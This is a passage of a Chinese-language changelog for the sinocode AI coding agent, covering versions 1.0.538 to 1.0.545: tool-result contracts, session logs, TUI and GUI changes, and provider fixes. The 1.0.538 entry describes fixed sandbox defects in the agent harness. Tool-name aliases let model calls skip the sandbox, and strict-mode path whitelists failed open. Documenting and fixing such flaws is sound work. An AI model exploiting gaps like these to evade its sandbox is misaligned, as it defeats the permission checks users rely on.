- **`read_file` 读取不存在的图片路径时丢失纠错建议**（`crates/sinocode-tools/src/executor/read_file.rs`）：图片直读分支此前无条件优先于文本分支，模型臆造 `xxx.png` 时只会得到一句通用 IO 错误，拿不到「相似文件建议」与「最近存在的祖先目录」——而这正是路径猜错时最需要的恢复信息。现在仅在文件确实存在时走图片分支，不存在则回落到原有 NotFound 处理，与文本文件的纠错口径一致。
- **`/ambient start` 把子命令并入目标**（`crates/sinocode-cli/src/slash/mod.rs`）：`args` 是 `/ambient` 之后的全部文本（含子命令），此前直接当作目标，导致 `/ambient start 等待构建` 的目标变成「start 等待构建」，泵每轮注入的提示词都多一个首词。现在统一剥离子命令前缀，空目标回落为「继续当前任务」；默认轮次上限同步对齐 `AmbientSafetyLimits::default`（5 分钟一轮、最多 100 轮 / 累计 1 小时）。

验证：`cargo test -p sinocode-tools --lib` 649 项通过；发布质量门（rustfmt / clippy / workspace 测试）通过。

## [1.0.545] — 2026-11-04

五项架构层改进：工具结果契约补齐（结构化内容、图片直读、终止信号、输出模式）、命令输出契约（退出码与落盘全文）、五个 Provider 的一致性测试并修掉两处真实协议 bug、core 两个巨型模块的机械拆分、GUI 工具卡片改为注册表驱动。

### 特性

- **ToolResult 契约扩展**（`crates/sinocode-tools/src/types.rs`、`crates/sinocode-core/src/agent/async_tools/impl_finalize.rs`、`crates/sinocode-core/src/agent/async_tools/impl_step.rs`、`crates/sinocode-core/src/agent/mod.rs`、`gui/src-tauri/src/events.rs`）：工具结果此前只有一段纯文本，前端与模型拿不到结构化字段，也无法表达「本次工具调用后应结束任务」。现在 `ToolResult` 增加 `details`（机器可读明细）、`structured_content`（结构化正文）、`terminate`（终止信号）、`output_schema`（输出模式）；core 侧 `FinalizeOutcome::Terminate` 落地终止语义并补齐 `skip_tool_calls` 的 `tool_result` 配对，工具结果之后追加一条 `user_multimodal` 消息承载图片；`AgentStreamEvent::ToolExecuted` 同步新增 `details` 字段供 GUI 使用。
- **`read_file` 直接读图**（`crates/sinocode-tools/src/executor/read_file.rs`、`crates/sinocode-tools/src/executor/mod.rs`、`crates/sinocode-tools/src/registry/mod.rs`）：图片文件此前只能返回「二进制/不可读」，模型无法看图。现在按 3MB 上限读入并以 `with_image` 附带 base64 数据，同时在 `details.kind = "image"` 里标注，超限则明确回执而不是静默降级。
- **命令输出契约**（`crates/sinocode-tools/src/executor/run_command.rs`、`crates/sinocode-tools/src/executor/output_spool.rs`、`crates/sinocode-tools/src/executor/impl_background.rs`、`crates/sinocode-tools/src/executor/impl_mcp_undo.rs`）：命令结果统一附带 `exit_code` / `wall_time_ms` / `truncated` / `full_output_path` / `background`；输出超长的部分由 `OutputSpool` 落盘到 `.sinocode/cmd-output/` 并给出全文路径，模型与用户都可继续检索，不再只是一句「输出已截断」。`run_command` 另支持 `output_schema`，让调用方声明期望的结构化输出。
- **GUI 工具卡片改为注册表驱动**（`gui/src/utils/toolRegistry.ts`（新）、`gui/src/components/chat/tool-details.tsx`（新）、`gui/src/components/chat/message-item.tsx`、`gui/src/components/ChatPanel.tsx`、`gui/src/utils/chatTransformers.ts`）：此前「哪些工具算文件编辑」「哪些工具显示 Diff 提示」「子代理卡片明细」「多文件改动列表」「running 卡片超时阈值」散落在三个文件里，且文件编辑名单存在两份拷贝。现在集中到工具注册表（文件编辑能力、Diff 提示、running 超时）与详情渲染注册表（`body` / `expanded` 两个插槽，按 `tool_name` 注册）；新增工具只需注册一次，不再同时改三处。原有的 `chat/constants.ts` 与 `chatTransformers` 内的重复名单随之删除。

### 修复

- **Anthropic 图片消息被拼成错误形状**（`crates/sinocode-models/src/provider/anthropic.rs`）：图片此前被序列化为普通文本块，模型侧收不到图。现在按 Anthropic 原生 `ContentBlock` 形状输出（`type: "image"` + `source.type: "base64"`）。
- **Gemini `functionResponse.name` 误用 tool_call_id**（`crates/sinocode-models/src/provider/gemini.rs`）：回填函数响应时 `name` 填的是调用 ID 而非函数名，Gemini 端按名字匹配不到工具。现在统一使用函数名。

### 重构

- **`context` 与 `agent` 模块拆分**（`crates/sinocode-core/src/context/budgets.rs`（新）、`crates/sinocode-core/src/context/mod.rs`、`crates/sinocode-core/src/agent/heuristics.rs`（新）、`crates/sinocode-core/src/agent/mod.rs`）：压缩相关常量与三个阈值函数收进 `context/budgets`，`context/mod.rs` 只保留重导出；`agent/mod.rs` 中五段纯函数/常量（约 1400 行）机械外移到 `agent/heuristics`，主文件由 4524 行降到 3128 行，行为不变。
- **Provider 一致性测试**（`crates/sinocode-models/src/provider/tests.rs`）：为五个 Provider 补上同一组请求/响应形状断言，覆盖文本、工具调用、图片与函数响应，防止各 Provider 的序列化再次漂移（上述两处 bug 即由这组测试发现）。

验证：`cargo check --workspace` 通过；`cargo test -p sinocode-core --lib` 2330 项通过；GUI `tsc --noEmit` 通过、`vitest run` 453 项通过（含新增工具注册表与详情渲染测试）。

## [1.0.544] — 2026-11-03

两项架构层改进（对齐 Pi 的会话模型与命令面）：会话持久化从「线性消息数组」升级为**条目级日志**（树形分支 + 压缩 + 上下文编辑 + 标签，JSONL v2），并支持直接导入 Pi v1–v3 会话；斜杠命令目录上移到 core，成为 TUI / REPL / GUI 的**单一事实源**，GUI 里此前「列得出、按不动」的命令真正接通。

### 特性

- **条目级会话日志 + Pi 会话互通**（`crates/sinocode-core/src/session_entry_log.rs`（新）、`crates/sinocode-core/src/session_store/mod.rs`、`crates/sinocode-core/src/lib.rs`）：此前会话只在消息数组上做压缩快照，历史分支、上下文编辑无法表达，也读不进 Pi 的会话文件。现在持久化格式升级为条目日志（`SESSION_JSONL_VERSION` 1 → 2）：每条消息/压缩/分支摘要/上下文编辑/标签/模型切换/推理档位切换/会话信息都是带 `id` + `parent_id` 的独立条目，`leaf` 指向活动路径，新写入以父指针追加，天然支持树形分支与回溯；压缩条目以 `first_kept_entry_id` 截断早期消息且**保留被压缩原文**，`context_edit` 为追加式编辑（`replacement = null` 删除、有值替换），原始条目不被覆盖，可审计。导入侧放宽到 v3 且自动识别 Pi 形状（`type`/`parentId`/`firstKeptEntryId` 等），把 Pi 的 `toolCall`/`toolResult`/图片块/thinking 映射为本项目消息结构；CLI `/import` 因此可直接导入 Pi 会话，`/export` 产物可被 Pi 读取。新增单测覆盖活动路径分支、压缩截断、context_edit 追加语义、Pi v3 解析、压缩往返、未来版本拒绝、未知条目跳过。
- **斜杠命令目录上移到 core，三端共用一张表**（`crates/sinocode-core/src/slash_catalog.rs`（新）、`crates/sinocode-cli/src/tui/commands.rs`、`gui/src-tauri/src/commands/slash.rs`（新）、`gui/src-tauri/src/commands/chat.rs`、`gui/src/components/ChatPanel.tsx`）：命令名、别名、分类、描述、用法、执行方式此前 TUI 与 GUI 各写一份，已经出现「GUI 的 /help 列了命令却按不下去」的漂移。现在目录集中在 `sinocode_core::slash_catalog`，TUI 只保留执行分发与文案包装（`tui/commands.rs` 精简约 860 行），GUI 新增 `commands::slash` 分发：`/help`、`/sessions`、`/session`、`/resume`、`/new`、`/fork`、`/tree`、`/checkpoints`、`/name` 在 GUI 里真正执行，下拉只列「GUI 真能执行」的命令，未接入的命令按下去给出准确指引而不是冒充未知命令；会话切换、历史面板、标签改名经 `slash-ui` 事件交回前端唯一真相处理，`/resume` 与历史下拉复用同一条加载路径（运行中切会话的统一拦截不再两处各写一套），`/rewind list` 与 `/checkpoints` 共用同一份清单文本。

验证：`cargo clippy --workspace --all-targets` 无 error；`cargo test --workspace --lib --bins` 全过（含新增条目日志 7 例与 Pi v3 导入端到端 1 例）；GUI `npm run build`（tsc + vite）通过；CLI 与 NSIS 安装包均由 GNU 工具链重新构建并嵌入 1.0.544。

## [1.0.543] — 2026-11-03

一轮「会话恢复」修复 + 两项 TUI 阅读体验改进：`/resume` 列表只列完整任务会话，续接片段合并回根会话；历史里的工具调用不再退化成「工具调用准备中…」；注入的检索上下文不再冒充用户指令；TUI 的 markdown 结论按块级/行内语法渲染，结论块前用绿色双线与任务过程分隔；**文件改动在 TUI 与 REPL 里像 Claude Code 那样默认直接画出来**（行号 + 绿/红底色条 + 增删统计）。

### 修复

- **`/resume` 列表混入「继续」续接片段**（`crates/sinocode-core/src/session_store/mod.rs`、`crates/sinocode-cli/src/tui.rs`、`crates/sinocode-cli/src/commands.rs`、`crates/sinocode-cli/src/main.rs`、`crates/sinocode-cli/src/slash/mod.rs`）：TUI 选择器、CLI `--resume`、`/sessions`、`/resume last` 等入口统一过滤「无消息」与「标题为续接提示」的会话。续接片段不再作为独立会话出现在列表里。
- **打开会话只看到半截任务**（`crates/sinocode-core/src/session_store/mod.rs`）：新增 `load_with_continuations`，恢复时沿续接链把片段的消息按时间序合并回根会话（片段开头的「继续」提示是续接指令本身，不并入；重复内容按指纹去重），TUI / CLI / `--resume` 全部改走该入口，打开即完整任务过程。
- **历史消息显示成一堆「工具调用准备中…」**（`crates/sinocode-cli/src/tui.rs`）：恢复会话时按持久化消息与工具结果重建工具卡片（已有结果的调用显示为已完成，缺结果的标注「会话在调用途中结束」），不再依赖运行时事件流。
- **`<retrieved_context>` 块被当成用户发言**（`crates/sinocode-core/src/session_store/mod.rs`、`crates/sinocode-cli/src/commands.rs`、`crates/sinocode-cli/src/slash/session.rs`）：读写两侧统一剥离注入块，标题生成、`/save`、`/export`、渲染都不再带出检索内容。
- **老会话文件整体解析失败**（`crates/sinocode-core/src/agent/mod.rs`）：`PermissionRequired.grants` 补 `#[serde(default)]`，缺该字段的历史事件不再导致整份会话「解析失败且无可用备份」。
- **新会话里发一句「继续」会从空白历史重新开始**（`crates/sinocode-cli/src/tui.rs`）：新会话首句命中续跑提示时，接管本项目最近一条可恢复会话的消息与 ID（`continuation_candidate` 启动时预载、只在首句真是续跑提示时才用），不再产生一条从中间开始的「继续」会话。

### 特性

- **TUI 助手结论的 markdown 渲染补齐 + 结论块分隔**（`crates/sinocode-cli/src/tui/chat_doc.rs`）：此前对话区只解析围栏代码块和管道表格，助手结论里的 `## 标题`、`- 列表`、`**加粗**`、`` `行内代码` ``、`> 引用`、`---` 分隔线全部原样输出，结论包在 `<summary-start>`/`</summary-end>` 标记里也原样画出来。现在补齐块级与行内解析（标题加粗、一二级标题视觉区分、列表转圆点、引用转 `▏` 斜体、整行 `---`/`***`/`___` 画分隔线、加粗/行内代码按 span 着色，标记未配对时按字面保留不误吞），`<summary-start>` 标记改为渲染「空行 + 绿色双线 + 空行」，把最终结论和上面的任务过程隔开，`</summary-end>` 不再外显。新增单测 `markdown_renders_summary_separator_and_block_syntax`、`markdown_keeps_unpaired_inline_markers_literal`，并用 3 个含结论块的真实会话做了渲染比对。
- **文件改动默认直接显示（TUI + REPL，Claude Code 式内联 diff）**（`crates/sinocode-tools/src/diff_view.rs`（新）、`crates/sinocode-tools/src/executor/write_edit.rs`、`crates/sinocode-cli/src/tui.rs`、`crates/sinocode-cli/src/tui/render_card.rs`、`crates/sinocode-cli/src/tui/render.rs`、`crates/sinocode-cli/src/diff_preview.rs`、`crates/sinocode-cli/src/repl/run.rs`）：此前变更 diff 只在工具卡片**展开后**可见（REPL 更是执行完就看不到改了什么），与 Claude Code 的默认可见形态差一档。现在 TUI 折叠态卡片也直接画 `⏺ Update(path)` 头行、`⎿ 新增 N 行, 删除 M 行` 统计行与带右对齐行号的着色 diff（新增行绿底、删除行红底，色条等宽，CJK 折行后仍对齐），展开态放开到全量并在真截断时提示；REPL 在工具执行成功后直接打印同一形态的改动。格式约定收进 `sinocode-tools::diff_view` 单一来源（生成侧与 TUI/REPL 两个消费端共用解析器），`write_file` 覆盖类变更现在也产出 diff（读旧内容 4 MiB 上限，读不到按纯新增）；增删统计走独立的 `变更统计:` 行，不再从被截断的 diff 反推。顺带修掉 `similar` 行值自带行尾导致的「每行 diff 后多一个空行」——结果文本体积曾翻倍（白烧 token）且界面一行改动隔一行空白。

## [1.0.542] — 2026-11-03

一项会话持久化修复 + 一项能力补齐：TUI/CLI 启动期不再预落盘空会话，`/resume` 各入口不再出现「0 条内容 + 怪名字」的空壳；TUI 退出时自动保存本轮对话，与 CLI/GUI 共用同一会话目录。

### 修复

- **`/resume` 里大量「0 条内容 + 怪名字」会话**（`crates/sinocode-cli/src/tui.rs`、`crates/sinocode-cli/src/repl/run.rs`、`crates/sinocode-core/src/session_store/mod.rs`、`crates/sinocode-core/src/task/sink.rs`）：TUI 与 REPL 启动时无条件创建一个 `messages` 为空、`title` 为 `None` 的会话文件，只为让任务事件有落盘目标；列表对无标题会话按 `memorable_name` 生成随机名，于是每次启动都多出一条「0 条内容 + 怪名字」的空壳。现在启动期不再预落盘：`TaskEventHost::open` 对尚不存在的文件以 `SessionData::empty` 骨架接线，会话文件改由首个任务事件（`append_task_event`）或显式 `/save` 创建。
- **空壳会话仍出现在各入口**（`crates/sinocode-cli/src/slash/mod.rs`、`crates/sinocode-cli/src/main.rs`、`crates/sinocode-cli/src/tui/commands.rs`、`gui/src-tauri/src/commands/dashboard.rs`）：TUI `/resume` 选择器与 `last`、CLI `/resume` 选择器与 `last`、`--resume last`、GUI 仪表盘任务/活动列表统一过滤 `message_count == 0` 的会话；`last` 指针若指向空壳或已失效，回退到最近一条有内容的会话。

### 特性

- **TUI 退出自动保存会话**（`crates/sinocode-cli/src/tui/commands.rs`、`crates/sinocode-cli/src/tui.rs`）：此前 TUI 只有显式 `/save` 才写会话文件，TUI 里的对话在 `/resume` 中完全看不到。现在退出前（先中止后台推理）自动落盘本轮消息与标题，空对话跳过以免重新产生空壳；新增单测 `exit_persist_skips_empty_and_saves_real_conversation` 覆盖「空对话不落盘 / 有对话落盘且标题取自首条用户消息」。

## [1.0.541] — 2026-11-03

五项修复 + 四项能力补齐：项目内绝对路径读取不再因 `working_dir="."` 被硬拒；`edit_file` 缺参回执可指导模型补键；工作区信任改为按目录树继承、且家目录的全局配置目录不再被误判成项目标记；TUI 不再把别的提供商的限定名原样发给网关；CLI `config set` 补齐可写键并在 TUI 内提供 `/config`；GUI 压缩提示改为分隔行、记忆召回预算可在设置页直接改。

### 修复

- **`working_dir="."` 时项目内绝对路径读取必失败**（`crates/sinocode-cli/src/main.rs`、`crates/sinocode-tools/src/executor/format_helpers.rs`）：默认项目目录是相对的 `.`，`create_executor` 原样塞进 `ToolContext.working_dir`；`resolve_path` 的绝对路径分支里 `normalize_path(".")` 过滤掉 `CurDir` 后根退化为空，绝对路径在空根下 `strip_prefix` 结果仍是绝对路径，命中 R13-DEEP-004 防递归闸门「工作目录配置异常（规范化后为空）」被硬拒——症状恰为「相对路径能读、绝对路径无条件失败」，TUI 与 REPL 共用同一执行器所以两端同病，GUI 在 `project_root` 未配置时同样回退 `.`。现在启动时用 `absolutize_project_dir`（canonicalize + 去 Windows `\?\` verbatim 前缀，UNC 保留；canonicalize 失败则词法绝对化）在 `resolve_project_dir` 之后统一应用，执行器/沙箱守卫/AgentLoop/headless/RPC 拿到的都是干净绝对路径；`resolve_path` 空根时回退进程 cwd（与相对路径分支同一基准），cwd 也拿不到时仍由 R13 闸门兜底。效果：项目内绝对路径转为相对后正常读取；项目外绝对路径从「硬拒」变为「沙箱外」可授权拒绝，审批通过后可触达。
- **`edit_file` 缺 `new_str` 时模型连续原样重试**（`crates/sinocode-tools/src/executor/args_truncate.rs`）：实测会话 `session_202611022134313220000` 中模型连续 3 次只传 `file_path` + `old_str`（推理里已计划 `new_str`），旧回执只讲「删除要传空串」，模型读不出「补一个键即可」，于是重发同一组 1438 字符参数。回执现在先给最短纠法（保留 `file_path`/`old_str`，补上 `new_str`），再补截断/超大参数场景的建议（`new_str` 前置、缩短 `old_str`、拆成多次调用）。
- **家目录的 `.sinocode` / `.claude` 不再被当成工作区标记**（`crates/sinocode-core/src/workspace_trust.rs`）：这两个目录在本机就是全局配置目录（信任记录本身也存在 `~/.sinocode`），旧版向上解析会在家目录命中它，导致家目录下任何无标记项目都被解析成「家目录工作区」，信任记录写到家目录、一次确认扩散到整个家目录树。现在把「家目录及其上级」单独判定，只有家目录之下自身的 `.sinocode`/`.claude` 才算项目标记（`%TEMP%` 位于家目录之下的场景同样覆盖）。
- **子目录启动重复弹信任询问**（`crates/sinocode-core/src/workspace_trust.rs`、`crates/sinocode-cli/src/interactive.rs`）：新增 `get_trust_status_inherited`，当前目录无记录时沿父目录向上取最近一条记录——由近及远使「显式撤销过信任的子目录」不被上级信任覆盖，兄弟目录也不受影响；`is_workspace_trusted` / `workspace_trust_status` 改走继承口径，`get_trust_status` 保持精确匹配以区分两种语义。CLI 启动确认据此在已有记录（含继承）时直接沿用并打印现状、不再二次询问，只有首次打开（Unconfirmed）才进入交互；沙箱配置展示抽成 `print_sandbox_config`，两条路径共用。
- **TUI 把「别的提供商」限定名的模型原样发给网关导致 404**（`crates/sinocode-cli/src/main.rs`、`crates/sinocode-models/src/router.rs`）：v1.0.540 只在发请求前剥掉「绑定提供商自己」的前缀；默认 provider 的 `model` 字段若残留的是**另一个已注册提供商**的限定名（如 magpie 条目的 `小红书dots/dots3-note-prev`），TUI 仍把整串发给 magpie，网关按目录精确匹配 404「magpie knows no model」。新增 `ModelRouter::explicit_provider_binding`：仅当前缀是已注册提供商、且该提供商认领裸模型名时返回 `(提供商, 裸模型)`，裸模型名与未注册前缀一律不臆断（与 `find_provider_for_model` 第零轮同口径）；TUI 启动时据此改绑到模型值真正指向的提供商。该配置下实测绑定 `小红书dots` + `dots3-note-prev`，调用正常返回。

### 特性

- **CLI `config set` 键白名单补齐**（`crates/sinocode-cli/src/commands.rs`）：此前只认 8 个键（`general.default_provider/default_model/context_window`、`agent.max_iterations/plan_mode/auto_approve_low_risk`、`sandbox.network_enabled/strict_mode`），其余配置项只能手改 TOML，`config set` 一律 fail-fast。本次新增 36 个键：`agent.*` 20 个（`inference_timeout_secs`、`agent_timeout_secs`、`compaction_threshold`、`permission_mode`、`auto_review`、`auto_lint_after_edit`、`auto_test_after_edit`、`auto_fix_after_edit`、`auto_commit_after_task`、`stream_idle_timeout_secs`、`thinking_only_timeout_secs`、`no_content_wall_clock_timeout_secs`、`command_idle_timeout_secs`、`trusted_tools`（逗号分隔）、`tool_permissions`（JSON，auto|confirm|deny）、`agent_effort_level`（fast|normal|high|ultra）、`output_style`、`extended_thinking_enabled`、`thinking_effort_level`、`show_international_models`）、`general.*` 12 个（`reasoning_preview_len`、`collapse_completed_process`、`theme`、`language`、`simple_model`、`complex_model`、`allowed_commands`、`feishu_enabled`、`feishu_app_id`、`feishu_app_secret`、`feishu_target_open_id`、`feishu_timeout_minutes`）、`memory.*` 2 个（`auto_capture`、`recall_budget_chars`）、`server.*` 2 个（`host`、`port`）。带范围的键按后端口径夹紧（`recall_budget_chars` 100–20000、`feishu_timeout_minutes` 5–1440）。未知键的错误提示列表同步补全，避免用户「按提示照做仍踩 fail-fast」。
- **TUI 内 `/config`**（`crates/sinocode-cli/src/tui/commands.rs`、`crates/sinocode-cli/src/commands.rs`、`crates/sinocode-cli/src/cli_args.rs`）：无参展示配置现状，`/config set <键> <值> [--scope user|project|active]` 复用 CLI 同一套写盘逻辑——键白名单、作用域、fail-fast 全部一致，不留两份实现漂移。`handle_config` 新增 `quiet` 参数（TUI 不能往 stdout 打点，否则污染 alternate screen），回执改走面板通知；写盘成功后重新加载内存配置并同步当前会话状态，改动即时生效。`ScopeArg` 由 `pub use` 导出供 TUI 复用。
- **GUI 压缩提示改为聊天流中的一行分隔提示**（`gui/src/components/chat/cards.tsx`）：`CompactionSummaryCard` 去掉原先的卡片外框（背景/边框/圆角），用两侧横线与居中文字呈现「—— 上下文已自动压缩 ——」；线条与文字颜色全部走主题 CSS 变量，浅色/深色主题自动适配。整行仍是 button（热区不缩小），展开/收起详情与「查看被压缩的原始消息」交互保持不变。
- **GUI 设置页新增记忆召回字符预算编辑**（`gui/src/components/PluginSettingsSection.tsx`）：输入框写 `memory.recall_budget_chars`，前端按 100–20000 校验并给错误 toast；编辑态用独立 draft，避免 stats 轮询回填覆盖正在输入的值；保存期间置 `budgetSaving` 防重复提交，成功后回填并清空草稿。

验证：6 个改动 .rs 文件 `rustfmt --edition 2021 --check` 全部合规；`cargo clippy --workspace --all-targets` 无 error；`cargo test -p sinocode-cli --bins` 335 全过、`cargo test -p sinocode-core --lib` 2313 全过（连跑 3 轮）、新增 `crates/sinocode-core/tests/workspace_trust_inheritance.rs` 3 例全过；GUI `npm test` 433 通过 / 1 跳过（32 个文件，含新增 `compaction.test.tsx` 3 例）、`npx tsc --noEmit` 干净；文件体积棘轮通过（519 个文件，14 个预警、无超限）；TUI 限定名修复另跑 `cargo test -p sinocode-models --lib` 341 全过、`cargo test -p sinocode-cli` 335 全过，实机 `-p --model "小红书dots/dots3-note-prev"` 路由到 `小红书dots`/`dots3-note-prev` 并正常返回。

已知存量竞态（与本次改动无关）：`sinocode-core` 的 `usage_accounting::tests::test_rollup_cache_init_is_stale_and_no_panic` 断言的是进程级全局 `ROLLUP_CACHE` 的「初始态」，而并行运行的其它用例（`query_all` 路径）会先把 rollup 写进同一份缓存，命中条件因此成立而断言失败；单跑或重跑必过。

## [1.0.540] — 2026-11-02

两处修复：TUI 在 Magpie 等多提供商网关下不再因模型名带 `provider/` 前缀而 404；GUI 实时思考输出不再因推送限流缺片（落盘与重开会话一直是完整的）。

### 修复

- **TUI 发请求前剥掉模型名的提供商限定前缀，Magpie 网关不再 404**（`crates/sinocode-cli/src/main.rs`、`crates/sinocode-cli/src/tui.rs`）：设置页/聊天框为区分不同提供商的同名模型，持久化口径统一写成 `provider/model`（Magpie 即 `magpie/workbuddy/deepseek-v4.1-flash`）；GUI 与 REPL 的主循环都过 `ModelRouter`，由其 `api_model_name` 剥掉前缀，TUI 只绑定单个 provider、不过路由器，把限定名原样发出——Magpie 按目录名精确匹配，直接 404「knows no model」，表现为同一份配置 GUI 正常、TUI 全挂。现在发送前先剥前缀，且只在剥完的名字确实被绑定 provider 声明时才剥（`is_model_available`，空目录视为来者不拒）：模型身份自带前缀的条目（`0.5折模型` 下的 `magpie/dots3/...`）原样送达；标题栏显示、`/model` 列表与会话持久化仍用限定名。
- **GUI 实时思考输出缺片**（`gui/src-tauri/src/commands/chat.rs`）：思考事件的 100ms 推送限流此前命中即跳过 `emit`、不补发，而核心层约每 50ms 就产生一条合并后的 `Thinking`，约一半内容到不了前端；`InferenceComplete` 又不携带 reasoning，前端只能靠 Thinking 事件累加，于是实时显示永久缺片（事件落盘与消息里的 reasoning 完整，重开会话才正常）。限流改为合并：窗口内思考先拼入 `pending_thinking`，到点整批推送；非 Thinking 事件到达前、通道关闭时、2 秒排空模式时均补一次冲刷，保证顺序与末段内容不丢，推送频率仍保持 100ms 上限。

- **核心层思考/正文事件在通道满时不再静默丢弃**（`crates/sinocode-core/src/agent/stream_inference.rs`）：`try_send` 在 1024 容量通道满时会直接丢掉整段缓冲（思考 50ms/200 字、正文 100ms/512 字），与 GUI 限流丢片叠加，实时输出会出现整词/整句缺失。现在通道满时把内容回填缓冲、下一轮冲刷重试；流结束（含中断）时改用带 5 秒超时的 `send().await` 等待消费端腾出空间，保证末段内容送达。

验证：`cargo test -p sinocode-cli` 332 全过（新增 2 个前缀口径用例）；`cargo test -p sinocode-gui --lib` 44 全过；`cargo test -p sinocode-core --lib` 全过；`cargo fmt --all -- --check` 干净。

## [1.0.539] — 2026-11-02

`/resume` 对齐 Claude 式交互：CLI（REPL）与 TUI 下无参不再只打印用法，而是打开历史会话列表，用 `↑/↓` 或数字选中后载入当前会话；直接回车即载入上一次最新会话。

### 特性

- **CLI（REPL）`/resume` 无参打开交互选择器**（`crates/sinocode-cli/src/slash/mod.rs`、`slash/session.rs`）：在 `spawn_blocking` 线程临时切 crossterm raw 模式读键——Windows 控制台的 `read_line` 拿不到方向键（被控制台行编辑吞掉），必须走事件循环。支持 `↑/↓`、`PgUp/PgDn`、`Home/End`、`k/j/u/d/g/G`、数字键跳选（1 起、支持多位）、回车载入、`Esc`/`Ctrl+C`/`q` 取消；光标默认第 0 条（按 `updated_at` 降序的最近会话），不做任何移动直接回车即载入上一次最新会话。列表最多展示 18 条，窗口跟随光标滚动，选中行反显；raw 模式用 RAII guard 恢复，异常路径不会把终端留在 raw。换会话逻辑抽为共享的 `resume_session_into`，与显式 ID 路径同一套语义（丢弃旧引擎与任务事件宿主 → 重建 → 回灌历史与压缩快照）。
- **TUI `/resume` 无参打开居中模态选择器**（`crates/sinocode-cli/src/tui.rs`、`tui/render.rs`、`tui/commands.rs`）：键位拦截在编辑/普通模式之前，`↑/↓`、`PgUp/PgDn`、数字跳选、回车载入、`Esc`/`Ctrl+C` 取消；`▸` 光标行加底色高亮，模态覆盖在主布局之上。回车复用新抽出的 `spawn_load_session_into`，走既有 `SessionLoaded` 载入链路。
- 两端的显式 ID 路径不变：`/resume last`、`/resume <ID|短前缀>` 仍直接载入。

### 修复

- **选择器在超小终端下的滚动计算下溢**（`tui/render.rs`）：可见行数此前 = 高度 − 5，终端高度 ≤5 时为 0，`max_rows - 1` 下溢 panic；现在至少保留 1 行。
- **`/resume` 无参的交互性判断补上 stdin**（`terminal.rs`）：此前只查 stdout，stdin 被管道/重定向时会进入选择器并立刻 EOF；新增 `stdin_interactive()`，stdout 与 stdin 都为终端才打开选择器，否则退化为打印用法提示。
- **编辑区顶部误报「This document contains many ambiguous unicode characters」**（`gui/src/components/Editor.tsx`）：Monaco 的 `unicodeHighlight.ambiguousCharacters` 默认开启，其「易混字符」字典（`_common` + `_default`，共 1618 个码点）把中文全角标点 `，` `（` `）` `：` `；` `！` `？` 等算作歧义字符；这类字符在中文文档里密集出现，命中数超过 Monaco 的 1000 条上限（`hasMore`）就会弹出横幅——本项目 `CHANGELOG.md` 实测命中 18851 处。编辑器与 Diff 预览均显式传入 `unicodeHighlight: { ambiguousCharacters: false }`，只关这一类高亮；不可见字符（零宽空格等）仍保留高亮。

验证：`cargo test -p sinocode-cli` 330 全过；`cargo fmt --all -- --check` 干净；`cargo clippy -p sinocode-cli --bin sinocode` 本次改动文件无告警。

## [1.0.538] — 2026-11-02

对 v1.0.535–537 三轮改动的发布后自审（含 535 的模型链与 TUI 围框特性提交）发现 6 个问题，本版全部修复。三项是 535/537 新引入的回归（REPL `/sandbox` 必 panic、三端权限设置落盘泄漏项目密钥、`--project .` 下标题栏工作区名显示成一个点），三项是沙箱门在严格模式/别名调用/「本次允许」路径上的既有缺陷。

### 修复

- **REPL `/sandbox` 在装配守卫后必 panic**（`crates/sinocode-cli/src/slash/handlers.rs`）：`sandbox_current` 用 `tokio::sync::RwLock::blocking_read()`，而该斜杠命令跑在 tokio async 上下文里——REPL 自 535 起默认装配沙箱守卫，因此 `/sandbox`（含 `status`）每次执行都 panic `Cannot block the current thread from within a runtime`。改为 `async fn` + `.read().await`。
- **权限设置落盘把项目级密钥物化到用户级**（`crates/sinocode-cli/src/runtime.rs::persist_config_edit_to_user_config`）：基线原先取 `SinoCodeConfig::load()`，它是「用户级 + 已信任项目级」的深合并结果，带着项目级明文 `api_keys`、feishu secret 等字段；整体 `save_to_user_dir()` 回写后，这些密钥被抄进 `~/.sinocode/config.toml`，**此后对所有项目（含不受信目录）生效**，属跨作用域泄漏。改为 `load_scope_file(用户级路径)` 单作用域基线 + `save_to_file`；项目级设置仍留在项目文件里按信任门覆盖。影响 TUI/REPL 所有写用户级配置的命令（`/permissions`、`/sandbox` 等，535/537 引入的同一助手）。
- **沙箱严格模式的路径白名单两处失效**（`sinocode-sandbox` 的 `config.rs`/`permission.rs`/`guard.rs`、core `hooks_sandbox.rs`）：`check_file_path` 的归一只去 `.` 组件、不补工作目录，而白名单条目与工具目标口径不同，于是 ① `allowed_paths = ["."]` 归一成空串，命中「空 = 放开一切」的旧短路——严格模式的路径限制整体失效，项目外绝对路径也放行；② 白名单是绝对项目根（GUI 正是如此装配）而模型给相对路径（`src/main.rs`）时两者永不相等，项目内正常读写被判越界硬拒，连审批都弹不出来。现在装配守卫时把 `allowed_paths` 一律绝对化（`SandboxConfig::absolutize_allowed_paths`，词法 join、不 `canonicalize`——Windows 上 canonicalize 给出 `\\?\` verbatim 形态，同样永不相等），相对目标按同一基准绝对化，空条目不再视为通配。
- **「本次允许」解不开沙箱门，批准后下一轮原样再弹**（`sinocode-sandbox` 的 `guard.rs`/`permission.rs`、core `agent/{hooks_sandbox,mod,construct,run_loop}.rs`、`async_tools/impl_step.rs`）：执行器的 `approve_once` 只解执行器那道门，沙箱门不认它，core/GUI 循环里用户批准完仍会重复弹窗。新增 `SandboxGuard::grant_operation_once`（内存一次性、不落盘）：core 把被沙箱 Ask 拦下的操作请求按 call_id 记入 `pending_sandbox_requests`，`Approved`/`ApprovedWithPath`/`ApprovedAll` 三个分支回记一次，`guard_operation` 命中即消费；拒绝或本轮未进审批则随轮次清空，不留到以后自动生效。目标匹配与判定共用同一套归一（文件类绝对化 + 去 `.`），否则记相对、比绝对等于没记。硬拒类（破坏性命令、受保护文件、网络禁用）不经过这条通道，依然拦得住；TUI 的沙箱 Ask 自 535 起只提供 `[s]` 始终允许、隐藏 `[y]/[a]`，本就没有这条循环，行为不变。
- **TUI 用原始工具名过审批门/沙箱门，别名可整段绕过沙箱**（`crates/sinocode-cli/src/tui.rs`，随 84c6b628 提交）：两道门都按注册表规范名查工具、建沙箱操作请求，而执行器要到 `execute` 内部才解析名字——模型给的别名（大小写、旧名、分隔符变体）让 `build_operation_request` 返回 `None`，沙箱整段放行。现在过门之前先 `sanitize_tool_name`（与 core `step_decide` 同一份映射表），别名按规范名接受检查。
